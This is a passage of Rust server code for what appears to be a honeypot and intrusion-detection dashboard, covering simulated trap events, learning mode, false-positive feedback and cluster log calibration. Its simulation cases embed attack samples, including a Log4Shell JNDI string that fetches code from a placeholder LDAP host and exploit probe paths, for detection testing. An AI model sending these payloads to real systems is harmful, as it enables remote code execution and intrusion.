                &probe,
                Some(SocketAddr::new(parsed_ip, 49112)),
                "quic_probe",
                "udp/simulator",
            );
        }
        "web_env_trap" => {
            let rule = traps::static_rule(0).unwrap();
            state.engine.record_event(
                Event {
                    id: String::new(),
                    timestamp: Utc::now(),
                    layer: "http".into(),
                    category: rule.category.into(),
                    severity: rule.severity.into(),
                    source_ip: sim_ip,
                    source_port: 0,
                    target: "/.env".into(),
                    action: "deceptive_decoy_tarpit".into(),
                    details: rule.description.into(),
                    payload_hex: hex::encode(b"GET /.env HTTP/1.1"),
                    user_agent: "Mozilla/5.0 (compatible; Nuclei - Open-source project github.com/projectdiscovery/nuclei)".into(),
                },
                true,
            );
        }
        "web_3xui_trap" => {
            let rule = traps::static_rule(2).unwrap();
            state.engine.record_event(
                Event {
                    id: String::new(),
                    timestamp: Utc::now(),
                    layer: "http".into(),
                    category: rule.category.into(),
                    severity: rule.severity.into(),
                    source_ip: sim_ip,
                    source_port: 0,
                    target: "/panel/api/inbounds".into(),
                    action: "deceptive_decoy_tarpit".into(),
                    details: rule.description.into(),
                    payload_hex: hex::encode(b"POST /panel/api/inbounds HTTP/1.1"),
                    user_agent: "python-requests/2.31.0".into(),
                },
                true,
            );
        }
        "react2shell_rsc" => {
            state.engine.record_event(
                Event {
                    id: String::new(),
                    timestamp: Utc::now(),
                    layer: "http".into(),
                    category: "cve_react2shell_rsc_trap".into(),
                    severity: "critical".into(),
                    source_ip: sim_ip,
                    source_port: 0,
                    target: "/".into(),
                    action: "deceptive_decoy_tarpit".into(),
                    details: "Попытка эксплуатации React2Shell / RSC Server Actions (CVE-2025-55182 / CVE-2025-66478)".into(),
                    payload_hex: hex::encode(b"POST / HTTP/1.1\r\nNext-Action: 40a1b2c3"),
                    user_agent: "Mozilla/5.0 React2Shell-Scanner/1.0".into(),
                },
                true,
            );
        }
        "log4shell_jndi" => {
            state.engine.record_event(
                Event {
                    id: String::new(),
                    timestamp: Utc::now(),
                    layer: "http".into(),
                    category: "cve_log4shell_jndi_trap".into(),
                    severity: "critical".into(),
                    source_ip: sim_ip,
                    source_port: 0,
                    target: "/".into(),
                    action: "deceptive_decoy_tarpit".into(),
                    details: "Попытка эксплуатации Log4Shell / JNDI-инъекции (CVE-2021-44228)".into(),
                    payload_hex: hex::encode(b"GET / HTTP/1.1\r\nUser-Agent: ${jndi:ldap://...}"),
                    user_agent: "${jndi:ldap://198.51.100.42:1389/Exploit}".into(),
                },
                true,
            );
        }
        "php2shell_probe" => {
            state.engine.record_event(
                Event {
                    id: String::new(),
                    timestamp: Utc::now(),
                    layer: "http".into(),
                    category: "cve_php2shell_probe_trap".into(),
                    severity: "high".into(),
                    source_ip: sim_ip,
                    source_port: 0,
                    target: "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php".into(),
                    action: "deceptive_decoy_tarpit".into(),
                    details: "Сканер PHP-уязвимостей / PHP2Shell (CVE-2026-109618, CVE-2026-109619)".into(),
                    payload_hex: hex::encode(b"POST /eval-stdin.php HTTP/1.1"),
                    user_agent: "curl/8.7.1".into(),
                },
                true,
            );
        }
        "honeytoken_login" => {
            let cfg = state.engine.config();
            let canary = cfg
                .honeytoken_logins
                .first()
                .cloned()
                .unwrap_or_else(|| "root".into());
            state.engine.record_event(
                Event {
                    id: String::new(),
                    timestamp: Utc::now(),
                    layer: "auth".into(),
                    category: "honeytoken_canary_login".into(),
                    severity: "critical".into(),
                    source_ip: sim_ip,
                    source_port: 0,
                    target: "/api/v1/auth/login".into(),
                    action: "honeytoken_trap_triggered".into(),
                    details: format!("Попытка входа под ложным Canary-аккаунтом «{canary}» (/api/v1/auth/login)"),
                    payload_hex: hex::encode(format!("username={canary}&password=***").as_bytes()),
                    user_agent: "Hydra v9.5 (Brute-Force Scanner)".into(),
                },
                true,
            );
        }
        other => {
            return Err((
                StatusCode::BAD_REQUEST,
                Json(json!({"error": format!("Неизвестный сценарий симуляции: {other}")})),
            ));
        }
    }

    Ok(Json(state.collect_honeypot()))
}

async fn handle_stream(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
    Query(q): Query<HashMap<String, String>>,
) -> Result<Sse<impl Stream<Item = Result<SseEvent, Infallible>>>, (StatusCode, Json<Value>)> {
    require_auth(&state, &headers, q.get("token").map(String::as_str))?;

    let init_payload = serde_json::to_string(&state.collect_honeypot()).unwrap_or_else(|_| "{}".into());
    let mut rx = state.sse_tx.subscribe();

    let (tx, stream_rx) = mpsc::channel::<Result<SseEvent, Infallible>>(16);
    tokio::spawn(async move {
        if tx
            .send(Ok(SseEvent::default().event("snapshot").data(init_payload)))
            .await
            .is_err()
        {
            return;
        }
        loop {
            match rx.recv().await {
                Ok(payload) => {
                    if tx
                        .send(Ok(SseEvent::default().event("update").data((*payload).clone())))
                        .await
                        .is_err()
                    {
                        break;
                    }
                }
                Err(broadcast::error::RecvError::Lagged(_)) => continue,
                Err(broadcast::error::RecvError::Closed) => break,
            }
        }
    });

    let stream = tokio_stream::wrappers::ReceiverStream::new(stream_rx);
    Ok(Sse::new(stream).keep_alive(
        KeepAlive::new()
            .interval(Duration::from_secs(25))
            .text("ping"),
    ))
}

// ---------------------------------------------------------------------------
// Self-Learning, Allow Paths, Feedback Loop & Log Calibration API (005)
// ---------------------------------------------------------------------------

async fn handle_learning_status(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    require_auth(&state, &headers, None)?;
    let corpus = sigdb::learning::load_clean_corpus(&state.data_dir);
    let watches = crate::analyzer::log_watch::load_log_watches(&state.data_dir);
    let lm_until = state.engine.learning_mode_until();
    let lm_rem_secs = lm_until
        .map(|t| (t - Utc::now()).num_seconds().max(0))
        .unwrap_or(0);
    Ok(Json(json!({
        "active": state.engine.is_learning_mode_active(),
        "until": lm_until.map(|t| t.to_rfc3339_opts(chrono::SecondsFormat::Millis, true)),
        "remaining_seconds": lm_rem_secs,
        "allow_paths_count": state.allow_paths.len(),
        "clean_corpus_count": corpus.len(),
        "log_watches_count": watches.len(),
        "stats": state.engine.learning_stats_snapshot(),
    })))
}

#[derive(Deserialize)]
struct LearningModeReq {
    enabled: bool,
    #[serde(default)]
    duration_hours: u64,
    #[serde(default)]
    clear_stats: bool,
}

async fn handle_learning_mode(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
    Json(req): Json<LearningModeReq>,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    require_auth(&state, &headers, None)?;
    let until = if req.enabled {
        let hrs = if req.duration_hours == 0 {
            24
        } else {
            req.duration_hours.clamp(1, 720)
        };
        Some(Utc::now() + chrono::Duration::hours(hrs as i64))
    } else {
        None
    };
    if req.clear_stats {
        state.engine.clear_learning_stats();
    }
    state.engine.set_learning_mode_until(until);
    let _ = state.store.save_learning_mode_until(until);
    state.trigger_broadcast();
    let lm_rem_secs = until
        .map(|t| (t - Utc::now()).num_seconds().max(0))
        .unwrap_or(0);
    Ok(Json(json!({
        "active": state.engine.is_learning_mode_active(),
        "until": until.map(|t| t.to_rfc3339_opts(chrono::SecondsFormat::Millis, true)),
        "remaining_seconds": lm_rem_secs,
    })))
}

async fn handle_get_allow_paths(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    require_auth(&state, &headers, None)?;
    Ok(Json(json!({ "allow_paths": state.allow_paths.list() })))
}

async fn handle_put_allow_paths(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
    Json(rules): Json<Vec<sigdb::learning::AllowPathRule>>,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    require_auth(&state, &headers, None)?;
    sigdb::learning::save_allow_paths(&state.data_dir, &rules).map_err(|e| {
        (
            StatusCode::INTERNAL_SERVER_ERROR,
            Json(json!({ "error": e })),
        )
    })?;
    state.allow_paths.replace(rules.clone());
    state.trigger_broadcast();
    Ok(Json(json!({ "saved": true, "allow_paths": rules })))
}

async fn handle_get_clean_corpus(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    require_auth(&state, &headers, None)?;
    Ok(Json(json!({ "samples": sigdb::learning::load_clean_corpus(&state.data_dir) })))
}

#[derive(Deserialize)]
struct NotAnAttackReq {
    #[serde(default)]
    ip: String,
    #[serde(default)]
    target: String,
    #[serde(default)]
    sig_id: String,
    #[serde(default)]
    user_agent: String,
    #[serde(default)]
    host: String,
    /// `"allow_path"`, `"disable_rule"`, `"audit_rule"`, or `"both"` (default)
    #[serde(default = "default_not_attack_action")]
    action: String,
    #[serde(default = "default_true_bool")]
    exact: bool,
    #[serde(default = "default_true_bool")]
    unban_ip: bool,
    #[serde(default = "default_true_bool")]
    add_to_corpus: bool,
    #[serde(default)]
    note: String,
}

fn default_not_attack_action() -> String {
    "both".to_string()
}
fn default_true_bool() -> bool {
    true
}

fn reload_sigdb_after_override(state: &AppState) -> usize {
    let (merged, ver) = sigdb::bundle::load_merged_from_dir(&state.data_dir);
    let count = merged.len();
    state
        .sigdb
        .swap(CompiledSignatureDb::compile(&merged, StackProfile::Generic));
    state.cluster.set_bundle_version(ver);
    count
}

async fn handle_not_an_attack(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
    Json(req): Json<NotAnAttackReq>,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    require_auth(&state, &headers, None)?;
    let mut unbanned = false;
    let mut added_allow = false;
    let mut added_corpus = false;
    let mut updated_override: Option<String> = None;

    let ip = req.ip.trim();
    if req.unban_ip && !ip.is_empty() && state.engine.is_blocked_str(ip) {
        state.engine.unblock_target(ip);
        unbanned = true;
        state
            .cluster
            .record_ban_delta("remove", ip, "not_an_attack_feedback", 0, "server");
    }

    let (method, path, query) = if !req.target.trim().is_empty() {
        sigdb::learning::parse_target_method_path_query(&req.target)
    } else {
        ("GET".to_string(), "/".to_string(), String::new())
    };

    let act = req.action.trim().to_ascii_lowercase();
    let want_path = act == "allow_path" || act == "both";
    let want_disable = act == "disable_rule" || act == "both";
    let want_audit = act == "audit_rule";

    if want_path && path != "/" && !sigdb::learning::is_suspicious_uri_part(&path) {
        let rule = sigdb::learning::AllowPathRule {
            id: format!("allow-{}", Utc::now().timestamp_millis()),
            method: method.clone(),
            path_prefix: path.clone(),
            exact: req.exact,
            user_agent_contains: String::new(),
            host_contains: req.host.trim().to_string(),
            note: if req.note.trim().is_empty() {
                "Marked not-an-attack via UI".into()
            } else {
                req.note.trim().to_string()
            },
            created_at: Utc::now(),
        };
        let (ok, list) = state.allow_paths.add_unique(rule);
        if ok {
            let _ = sigdb::learning::save_allow_paths(&state.data_dir, &list);
            added_allow = true;
        }
    }

    if req.add_to_corpus && path != "/" && !sigdb::learning::is_suspicious_uri_part(&path) {
        let sample = sigdb::learning::CleanCorpusSample {
            method,
            path,
            query,
            user_agent: req.user_agent.trim().to_string(),
            host: req.host.trim().to_string(),
            note: if req.note.trim().is_empty() {
                "User feedback clean sample".into()
            } else {
                req.note.trim().to_string()
            },
            created_at: Utc::now(),
        };
        if let Ok(ok) = sigdb::learning::append_clean_corpus_sample(&state.data_dir, sample) {
            added_corpus = ok;
        }
    }

    let sig_id = req.sig_id.trim();
    if !sig_id.is_empty() && (want_disable || want_audit) {
        let mut ovs = sigdb::bundle::load_overrides(&state.data_dir);
        let ov = sigdb::bundle::SignatureOverride {
            id: sig_id.to_string(),
            mode: if want_audit {
                Some(sigdb::SigMode::Audit)
            } else {
                None
            },
            disabled: if want_disable { Some(true) } else { None },
            severity: None,
            note: Some(if req.note.trim().is_empty() {
                "Disabled via not-an-attack feedback".into()
            } else {
                req.note.trim().to_string()
            }),
        };
        if let Some(existing) = ovs.iter_mut().find(|o| o.id == sig_id) {
            *existing = ov;
        } else {
            ovs.push(ov);
        }
        let _ = sigdb::bundle::save_overrides(&state.data_dir, &ovs);
        reload_sigdb_after_override(&state);
        updated_override = Some(if want_disable {
            "disabled".into()
        } else {
            "audit".into()
        });
    }

    state.trigger_broadcast();
    Ok(Json(json!({
        "ok": true,
        "unbanned": unbanned,
        "added_allow_path": added_allow,
        "added_clean_corpus": added_corpus,
        "override": updated_override,
    })))
}

#[derive(Deserialize)]
struct ConfirmAttackReq {
    #[serde(default)]
    ip: String,
    #[serde(default)]
    sig_id: String,
    #[serde(default)]
    escalate_rule: bool,
    #[serde(default)]
    duration_seconds: u64,
    #[serde(default)]
    note: String,
}

async fn handle_confirm_attack(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
    Json(req): Json<ConfirmAttackReq>,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    require_auth(&state, &headers, None)?;
    let mut banned = false;
    let mut escalated = false;

    let ip = req.ip.trim();
    if !ip.is_empty() {
        let reason = if req.note.trim().is_empty() {
            format!("confirmed_attack {}", req.sig_id.trim())
        } else {
            req.note.trim().to_string()
        };
        let dur = normalize_block_duration_seconds(req.duration_seconds);
        if state.engine.block_target_with_duration(ip, &reason, 1, dur) {
            state
                .cluster
                .record_ban_delta("add", ip, &reason, dur, "server");
            banned = true;
        }
    }

    let sig_id = req.sig_id.trim();
    if req.escalate_rule && !sig_id.is_empty() {
        let mut ovs = sigdb::bundle::load_overrides(&state.data_dir);
        let ov = sigdb::bundle::SignatureOverride {
            id: sig_id.to_string(),
            mode: Some(sigdb::SigMode::InstantBan),
            disabled: None,
            severity: None,
            note: Some("Escalated to instant_ban via user feedback".into()),
        };
        if let Some(existing) = ovs.iter_mut().find(|o| o.id == sig_id) {
            *existing = ov;
        } else {
            ovs.push(ov);
        }
        let _ = sigdb::bundle::save_overrides(&state.data_dir, &ovs);
        reload_sigdb_after_override(&state);
        escalated = true;
    }

    state.trigger_broadcast();
    Ok(Json(json!({
        "ok": true,
        "banned": banned,
        "escalated": escalated,
    })))
}

fn is_bruteforce_event(ev: &Event) -> bool {
    let cat = ev.category.to_ascii_lowercase();
    let det = ev.details.to_ascii_lowercase();
    const CAT_NEEDLES: &[&str] = &[
        "bruteforce",
        "auth_fail",
        "invalid_user",
        "kex_exchange",
        "ssh_",
        "sftp_",
        "sip_auth",
        "voip_",
        "asterisk_",
        "freeswitch_",
        "mail_",
        "db_postgres_auth_fail",
        "db_mysql_auth_fail",
        "db_mongodb_auth_fail",
        "db_redis_probe",
        "login_fail",
        "password",
        "credential",
    ];
    if CAT_NEEDLES.iter().any(|n| cat.contains(n)) {
        return true;
    }
    const DET_NEEDLES: &[&str] = &[
        "failed password",
        "invalid user",
        "authentication failed",
        "access denied for user",
        "wrong password",
    ];
    DET_NEEDLES.iter().any(|n| det.contains(n))
}

fn extract_event_node(details: &str) -> String {
    let d = details.trim_start();
    if let Some(rest) = d.strip_prefix('[') {
        if let Some(end) = rest.find(']') {
            let tag = &rest[..end];
            if !tag.is_empty()
                && tag.len() <= 32
                && tag
                    .bytes()
                    .all(|b| b.is_ascii_alphanumeric() || b == b'-' || b == b'_')
            {
                return tag.to_string();
            }
        }
    }
    "server".to_string()
}

async fn handle_bruteforce_candidates(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
    Query(q): Query<HashMap<String, String>>,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    require_auth(&state, &headers, None)?;
    let min_hits = q
        .get("min_hits")
        .and_then(|s| s.parse::<u64>().ok())
        .unwrap_or(2)
        .max(1);

    let snap = state.engine.snapshot();
    // (hits, categories, nodes, sample_target, sample_details)
    let mut map: HashMap<String, (u64, Vec<String>, Vec<String>, String, String)> = HashMap::new();
    for ev in &snap.events {
        if !is_bruteforce_event(ev) {
            continue;
        }
        let ip = ev.source_ip.trim();
        if ip.is_empty()
            || state.engine.is_whitelisted_str(ip)
            || state.cluster.is_registered_agent_ip(ip)
        {
            continue;
        }
        let node = extract_event_node(&ev.details);
        let ent = map.entry(ip.to_string()).or_insert_with(|| {
            (
                0,
                Vec::new(),
                Vec::new(),
                ev.target.clone(),
                ev.details.chars().take(180).collect(),
            )
        });
        ent.0 += 1;
        if !ent.1.contains(&ev.category) && ent.1.len() < 8 {
            ent.1.push(ev.category.clone());
        }
        if !ent.2.contains(&node) && ent.2.len() < 32 {
            ent.2.push(node);
        }
    }

    let mut items: Vec<Value> = map
        .into_iter()
        .filter(|(_, (hits, ..))| *hits >= min_hits)
        .map(|(ip, (hits, mut cats, mut nodes, sample_target, sample_details))| {
            cats.sort();
            nodes.sort();
            let already_blocked = state.engine.is_blocked_str(&ip);
            json!({
                "ip": ip,
                "hits": hits,
                "categories": cats,
                "nodes": nodes,
                "sample_target": sample_target,
                "sample_details": sample_details,
                "already_blocked": already_blocked,
            })
        })
        .collect();
    items.sort_by(|a, b| {
        b.get("hits")
            .and_then(|x| x.as_u64())
            .unwrap_or(0)
            .cmp(&a.get("hits").and_then(|x| x.as_u64()).unwrap_or(0))
    });

    Ok(Json(json!({
        "min_hits": min_hits,
        "count": items.len(),
        "candidates": items,
    })))
}

#[derive(Clone, serde::Serialize, Deserialize)]
struct CalibrateReq {
    path: String,
    #[serde(default = "default_nginx_fmt")]
    format: String,
    #[serde(default = "default_max_lines")]
    max_lines: usize,
    #[serde(default)]
    custom_regex: String,
    #[serde(default)]
    agent_id: String,
}

fn default_nginx_fmt() -> String {
    "auto".to_string()
}
fn default_max_lines() -> usize {
    100_000
}

fn is_all_nodes(s: &str) -> bool {
    s.trim().eq_ignore_ascii_case("all")
}

fn agent_listen_port(state: &AppState) -> u16 {
    state
        .cluster_settings
        .read()
        .map(|s| s.agent_listen_port)
        .unwrap_or(deploy::DEFAULT_AGENT_LISTEN_PORT)
}

fn online_agent_targets(state: &AppState) -> Vec<(String, String)> {
    let port = agent_listen_port(state);
    state
        .cluster
        .list_agents()
        .into_iter()
        .filter(|a| a.status == "online" && !a.remote_ip.trim().is_empty())
        .map(|a| (a.agent_id, format!("http://{}:{port}", a.remote_ip.trim())))
        .collect()
}

fn resolve_agent_url(state: &AppState, agent_id: &str) -> Result<Option<String>, (StatusCode, Json<Value>)> {
    let aid = agent_id.trim();
    if aid.is_empty() || aid.eq_ignore_ascii_case("server") {
        return Ok(None);
    }
    let ag = state
        .cluster
        .list_agents()
        .into_iter()
        .find(|a| a.agent_id == aid)
        .ok_or_else(|| {
            (
                StatusCode::NOT_FOUND,
                Json(json!({ "error": format!("agent '{aid}' not found") })),
            )
        })?;
    if ag.status != "online" || ag.remote_ip.trim().is_empty() {
        return Err((
            StatusCode::BAD_GATEWAY,
            Json(json!({ "error": format!("agent '{aid}' is offline") })),
        ));
    }
    let port = agent_listen_port(state);
    Ok(Some(format!("http://{}:{port}", ag.remote_ip.trim())))
}

fn proxy_client() -> reqwest::Client {
    reqwest::Client::builder()
        .timeout(Duration::from_secs(20))
        .no_proxy()
        .build()
        .unwrap_or_else(|_| reqwest::Client::new())
}

fn run_local_calibrate(state: &AppState, req: &CalibrateReq) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    let db = state.sigdb.load();
    let allow = state.allow_paths.clone();
    let custom = if req.custom_regex.trim().is_empty() {
        None
    } else {
        Some(req.custom_regex.trim())
    };
    let report = sigdb::learning::analyze_log_dry_run(
        std::path::Path::new(req.path.trim()),
        &req.format,
        req.max_lines,
        &db,
        &allow,
        custom,
    )
    .map_err(|e| (StatusCode::BAD_REQUEST, Json(json!({ "error": e }))))?;
    Ok(Json(json!(report)))
}

async fn handle_learning_calibrate(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
    Json(req): Json<CalibrateReq>,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    require_auth(&state, &headers, None)?;
    if is_all_nodes(&req.agent_id) {
        let mut results: Vec<(String, Result<Value, String>)> = Vec::new();
        let local_res = run_local_calibrate(&state, &req)
            .map(|j| j.0)
            .map_err(|(_, e)| {
                e.0.get("error")
                    .and_then(|v| v.as_str())
                    .unwrap_or("local error")
                    .to_string()
            });
        results.push(("server".to_string(), local_res));

        let client = proxy_client();
        let token = state.cluster.agent_token();
        let mut remote_req = req.clone();
        remote_req.agent_id.clear();
        let mut set = tokio::task::JoinSet::new();
        for (aid, base) in online_agent_targets(&state) {
            let cli = client.clone();
            let tok = token.clone();
            let body = remote_req.clone();
            set.spawn(async move {
                let res = async {
                    let resp = cli
                        .post(format!("{base}/api/v1/cluster/learning/calibrate"))
                        .bearer_auth(&tok)
                        .json(&body)
                        .send()
                        .await
                        .map_err(|e| format!("proxy: {e}"))?;
                    let st = resp.status();
                    let val: Value = resp.json().await.map_err(|_| "invalid json".to_string())?;
                    if !st.is_success() {
                        let msg = val
                            .get("error")
                            .and_then(|v| v.as_str())
                            .unwrap_or("agent error");
                        return Err(format!("HTTP {st}: {msg}"));
                    }
                    Ok(val)
                }
                .await;
                (aid, res)
            });
        }
        while let Some(joined) = set.join_next().await {
            if let Ok(item) = joined {
                results.push(item);
            }
        }
        results.sort_by(|a, b| a.0.cmp(&b.0));

        let mut total_lines = 0u64;
        let mut parsed_lines = 0u64;
        let mut benign_2xx_lines = 0u64;
        let mut error_4xx_lines = 0u64;
        let mut auth_failed_lines = 0u64;
        let mut auth_ok_lines = 0u64;
        let mut discovered_files: Vec<Value> = Vec::new();
        let mut nodes: Vec<Value> = Vec::new();
        let mut fp_map: HashMap<String, (String, String, u64, u64, u64, String, Vec<String>)> =
            HashMap::new();
        let mut atk_map: HashMap<(String, String), (u64, String, Vec<String>)> = HashMap::new();

        for (aid, res) in results {
            match res {
                Ok(v) => {
                    let tl = v.get("total_lines").and_then(|x| x.as_u64()).unwrap_or(0);
                    let pl = v.get("parsed_lines").and_then(|x| x.as_u64()).unwrap_or(0);
                    total_lines += tl;
                    parsed_lines += pl;
                    benign_2xx_lines += v.get("benign_2xx_lines").and_then(|x| x.as_u64()).unwrap_or(0);
                    error_4xx_lines += v.get("error_4xx_lines").and_then(|x| x.as_u64()).unwrap_or(0);
                    auth_failed_lines += v.get("auth_failed_lines").and_then(|x| x.as_u64()).unwrap_or(0);
                    auth_ok_lines += v.get("auth_ok_lines").and_then(|x| x.as_u64()).unwrap_or(0);
                    if let Some(arr) = v.get("discovered_files").and_then(|x| x.as_array()) {
                        for df in arr {
                            let mut obj = df.clone();
                            if let Some(m) = obj.as_object_mut() {
                                m.insert("agent_id".into(), json!(aid));
                            }
                            discovered_files.push(obj);
                        }
                    }
                    if let Some(arr) = v.get("fp_candidates").and_then(|x| x.as_array()) {
                        for f in arr {
                            let sig = f.get("sig_id").and_then(|x| x.as_str()).unwrap_or("").to_string();
                            if sig.is_empty() {
                                continue;
                            }
                            let sev = f.get("severity").and_then(|x| x.as_str()).unwrap_or("").to_string();
                            let sp = f.get("sample_path").and_then(|x| x.as_str()).unwrap_or("").to_string();
                            let hits = f.get("hit_count").and_then(|x| x.as_u64()).unwrap_or(0);
                            let uips = f.get("unique_ips").and_then(|x| x.as_u64()).unwrap_or(0);
                            let s200 = f.get("status_200_count").and_then(|x| x.as_u64()).unwrap_or(0);
                            let act = f.get("suggested_action").and_then(|x| x.as_str()).unwrap_or("").to_string();
                            let ent = fp_map.entry(sig).or_insert((sev, sp, 0, 0, 0, act, Vec::new()));
                            ent.2 += hits;
                            ent.3 += uips;
                            ent.4 += s200;
                            if !ent.6.contains(&aid) {
                                ent.6.push(aid.clone());
                            }
                        }
                    }
                    if let Some(arr) = v.get("attack_candidates").and_then(|x| x.as_array()) {
                        for a in arr {
                            let ip = a.get("ip").and_then(|x| x.as_str()).unwrap_or("").to_string();
                            let cat = a.get("category").and_then(|x| x.as_str()).unwrap_or("").to_string();
                            if ip.is_empty() {
                                continue;
                            }
                            let cnt = a.get("count").and_then(|x| x.as_u64()).unwrap_or(0);
                            let st = a.get("sample_target").and_then(|x| x.as_str()).unwrap_or("").to_string();
                            let ent = atk_map.entry((ip, cat)).or_insert((0, st, Vec::new()));
                            ent.0 += cnt;
                            if !ent.2.contains(&aid) {
                                ent.2.push(aid.clone());
                            }
                        }
                    }
                    nodes.push(json!({
                        "agent_id": aid,
                        "ok": true,
                        "total_lines": tl,
                        "parsed_lines": pl,
                    }));
                }
                Err(e) => {
                    nodes.push(json!({
                        "agent_id": aid,
                        "ok": false,
                        "error": e,
                    }));
                }
            }
        }

        let mut fp_candidates: Vec<Value> = fp_map
            .into_iter()
            .map(|(sig_id, (severity, sample_path, hit_count, unique_ips, status_200_count, suggested_action, mut ns))| {
                ns.sort();
                json!({
                    "sig_id": sig_id,
                    "severity": severity,
                    "sample_path": sample_path,
                    "hit_count": hit_count,
                    "unique_ips": unique_ips,
                    "status_200_count": status_200_count,
                    "suggested_action": suggested_action,
                    "nodes": ns,
                })
            })
            .collect();
        fp_candidates.sort_by(|a, b| {
            b.get("hit_count").and_then(|x| x.as_u64()).unwrap_or(0)
                .cmp(&a.get("hit_count").and_then(|x| x.as_u64()).unwrap_or(0))
        });

        let mut attack_candidates: Vec<Value> = atk_map
            .into_iter()
            .map(|((ip, category), (count, sample_target, mut ns))| {
                ns.sort();
                json!({
                    "ip": ip,
                    "category": category,
                    "count": count,
                    "sample_target": sample_target,
                    "nodes": ns,
                })
            })
            .collect();
        attack_candidates.sort_by(|a, b| {
            b.get("count").and_then(|x| x.as_u64()).unwrap_or(0)
                .cmp(&a.get("count").and_then(|x| x.as_u64()).unwrap_or(0))
        });
        attack_candidates.truncate(20);

        return Ok(Json(json!({
            "mode": "all",
            "path": req.path.trim(),
            "format": req.format,
            "discovered_files": discovered_files,
            "total_lines": total_lines,
            "parsed_lines": parsed_lines,
            "benign_2xx_lines": benign_2xx_lines,
            "error_4xx_lines": error_4xx_lines,
            "auth_failed_lines": auth_failed_lines,
            "auth_ok_lines": auth_ok_lines,
            "fp_candidates": fp_candidates,
            "attack_candidates": attack_candidates,
            "nodes": nodes,
        })));
    }

    if let Some(base) = resolve_agent_url(&state, &req.agent_id)? {
        let resp = proxy_client()
            .post(format!("{base}/api/v1/cluster/learning/calibrate"))
            .bearer_auth(state.cluster.agent_token())
            .json(&req)
            .send()
            .await
            .map_err(|e| (StatusCode::BAD_GATEWAY, Json(json!({ "error": format!("agent proxy: {e}") }))))?;
        let status = StatusCode::from_u16(resp.status().as_u16()).unwrap_or(StatusCode::BAD_GATEWAY);
        let body: Value = resp.json().await.unwrap_or_else(|_| json!({"error": "invalid agent json"}));
        if !status.is_success() {
            return Err((status, Json(body)));
        }
        return Ok(Json(body));
    }
    run_local_calibrate(&state, &req)
}

async fn handle_cluster_learning_calibrate(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
    Json(req): Json<CalibrateReq>,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    if !state.cluster.verify_agent_token(&headers) {
        return Err((StatusCode::UNAUTHORIZED, Json(json!({"error": "invalid agent token"}))));
    }
    run_local_calibrate(&state, &req)
}

#[derive(Clone, serde::Serialize, Deserialize)]
struct DiscoverLogsReq {
    path: String,
    #[serde(default = "default_discover_depth")]
    max_depth: usize,
    #[serde(default = "default_discover_files")]
    max_files: usize,
    #[serde(default)]
    agent_id: String,
}

fn default_discover_depth() -> usize {
    4
}
fn default_discover_files() -> usize {
    64
}

async fn handle_learning_discover_logs(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
    Json(req): Json<DiscoverLogsReq>,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    require_auth(&state, &headers, None)?;
    if is_all_nodes(&req.agent_id) {
        let mut results: Vec<(String, Result<Vec<Value>, String>)> = Vec::new();
        let local_files: Vec<Value> = sigdb::learning::discover_log_files(
            std::path::Path::new(req.path.trim()),
            req.max_depth,
            req.max_files,
        )
        .into_iter()
        .map(|f| json!({"agent_id": "server", "path": f.path, "format": f.format, "size_bytes": f.size_bytes}))
        .collect();
        results.push(("server".to_string(), Ok(local_files)));

        let client = proxy_client();
        let token = state.cluster.agent_token();
        let mut remote_req = req.clone();
        remote_req.agent_id.clear();
        let mut set = tokio::task::JoinSet::new();
        for (aid, base) in online_agent_targets(&state) {
            let cli = client.clone();
            let tok = token.clone();
            let body = remote_req.clone();
            set.spawn(async move {
                let res = async {
                    let resp = cli
                        .post(format!("{base}/api/v1/cluster/learning/discover-logs"))
                        .bearer_auth(&tok)
                        .json(&body)
                        .send()
                        .await
                        .map_err(|e| format!("proxy: {e}"))?;
                    let st = resp.status();
                    let val: Value = resp.json().await.map_err(|_| "invalid json".to_string())?;
                    if !st.is_success() {
                        let msg = val.get("error").and_then(|v| v.as_str()).unwrap_or("agent error");
                        return Err(format!("HTTP {st}: {msg}"));
                    }
                    let files = val
                        .get("files")
                        .and_then(|x| x.as_array())
                        .cloned()
                        .unwrap_or_default()
                        .into_iter()
                        .map(|mut f| {
                            if let Some(m) = f.as_object_mut() {
                                m.insert("agent_id".into(), json!(aid));
                            }
                            f
                        })
                        .collect();
                    Ok(files)
                }
                .await;
                (aid, res)
            });
        }
        while let Some(joined) = set.join_next().await {
            if let Ok(item) = joined {
                results.push(item);
            }
        }
        results.sort_by(|a, b| a.0.cmp(&b.0));

        let mut all_files: Vec<Value> = Vec::new();
        let mut nodes: Vec<Value> = Vec::new();
        for (aid, res) in results {
            match res {
                Ok(fs) => {
                    nodes.push(json!({"agent_id": aid, "ok": true, "count": fs.len()}));
                    all_files.extend(fs);
                }
                Err(e) => {
                    nodes.push(json!({"agent_id": aid, "ok": false, "error": e}));
                }
            }
        }
        return Ok(Json(json!({
            "mode": "all",
            "path": req.path.trim(),
            "count": all_files.len(),
            "files": all_files,
            "nodes": nodes,
        })));
    }

    if let Some(base) = resolve_agent_url(&state, &req.agent_id)? {
        let resp = proxy_client()
            .post(format!("{base}/api/v1/cluster/learning/discover-logs"))
            .bearer_auth(state.cluster.agent_token())
            .json(&req)
            .send()
            .await
